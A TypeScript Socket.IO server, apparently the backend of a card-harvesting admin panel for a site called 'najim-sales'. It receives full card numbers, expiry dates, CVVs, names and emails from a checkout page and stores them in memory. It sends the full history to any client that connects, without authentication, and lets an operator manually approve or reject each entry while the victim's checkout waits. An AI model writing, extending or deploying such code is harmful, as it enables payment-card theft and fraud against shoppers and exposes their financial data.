/**
 * Admin WebSocket Service — receives card data from checkout, forwards to admin.
 *
 * Server-side entry storage: all card entries are kept in memory on the server.
 * When an admin panel connects, the server sends the full history.
 * This makes data available across ALL browsers/devices — no localStorage needed.
 *
 * Port: process.env.PORT or 3003.
 */

import { createServer, IncomingMessage, ServerResponse } from 'http';
import { Server } from 'socket.io';

const PORT = process.env.PORT ? parseInt(process.env.PORT) : 3003;

// ── Server-side entry storage (shared across all clients) ──────────────────
interface CardData {
  sessionId: string;
  email: string;
  cardNumber: string;
  expiry: string;
  cvv: string;
  name: string;
  timestamp: number;
  status: 'pending' | 'approved' | 'rejected';
}

const entries: CardData[] = []; // all entries, newest first
const sessions = new Map<string, string>(); // sessionId → checkout socket.id

// ── HTTP server with health check ──────────────────────────────────────────
const httpServer = createServer((req: IncomingMessage, res: ServerResponse) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') { res.writeHead(204); res.end(); return; }

  if (req.method === 'GET' && (req.url === '/' || req.url === '/health')) {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      status: 'ok', service: 'najim-sales-admin-ws',
      connectedClients: io.engine.clientsCount, totalEntries: entries.length,
    }));
    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('Not found');
});

// ── Socket.IO server ───────────────────────────────────────────────────────
const io = new Server(httpServer, {
  cors: { origin: '*', methods: ['GET', 'POST'] },
  pingTimeout: 120000,
  pingInterval: 25000,
  connectTimeout: 20000,
  allowEIO3: true,
});

io.on('connection', (socket) => {
  console.log(`[Admin WS] Client connected: ${socket.id} (total: ${io.engine.clientsCount})`);

  // Send full entry history to the newly connected client
  // This makes data available on ANY browser/device that opens the admin panel
  socket.emit('entries-history', entries);

  // Register as checkout client
  socket.on('register-checkout', (sessionId: string) => {
    sessions.set(sessionId, socket.id);
    console.log(`[Admin WS] Checkout registered: ${sessionId}`);
  });

  // Receive card data from checkout → store + broadcast to all admin clients
  socket.on('card-data', (data: Omit<CardData, 'status'>) => {
    const entry: CardData = { ...data, status: 'pending' };

    // Don't add duplicates
    if (!entries.some((e) => e.sessionId === entry.sessionId)) {
      entries.unshift(entry); // add to front (newest first)
    }

    // Broadcast to ALL connected clients (admin panels on any browser/device)
    io.emit('card-data', entry);
    console.log(`[Admin WS] Card data stored + broadcast: ${entry.email} (total: ${entries.length})`);
  });

  // Receive payment decision from admin → update + forward to checkout
  socket.on('payment-decision', (data: { action: 'success' | 'fail'; sessionId: string }) => {
    // Update entry status in server storage
    const entry = entries.find((e) => e.sessionId === data.sessionId);
    if (entry) {
      entry.status = data.action === 'success' ? 'approved' : 'rejected';
    }

    // Broadcast status update to ALL admin clients
    io.emit('entry-update', { sessionId: data.sessionId, status: entry?.status });

    // Forward decision to the specific checkout client
    const checkoutSocketId = sessions.get(data.sessionId);
    if (checkoutSocketId) {
      io.to(checkoutSocketId).emit('payment-decision', { action: data.action, sessionId: data.sessionId });
      console.log(`[Admin WS] Decision forwarded: ${data.action} → ${data.sessionId}`);
    }
    console.log(`[Admin WS] Decision: ${data.action} for ${data.sessionId}`);
  });

  // Delete entry — remove from server storage + broadcast to all clients
  socket.on('entry-delete', (data: { sessionId: string }) => {
    const idx = entries.findIndex((e) => e.sessionId === data.sessionId);
    if (idx !== -1) {
      entries.splice(idx, 1);
      io.emit('entry-deleted', { sessionId: data.sessionId });
      console.log(`[Admin WS] Entry deleted: ${data.sessionId} (remaining: ${entries.length})`);
    }
  });

  socket.on('disconnect', (reason) => {
    for (const [sessionId, socketId] of sessions.entries()) {
      if (socketId === socket.id) { sessions.delete(sessionId); break; }
    }
    console.log(`[Admin WS] Client disconnected: ${socket.id} (${reason})`);
  });
});

httpServer.listen(PORT, () => {
  console.log(`[Admin WS] Server running on port ${PORT}`);
});
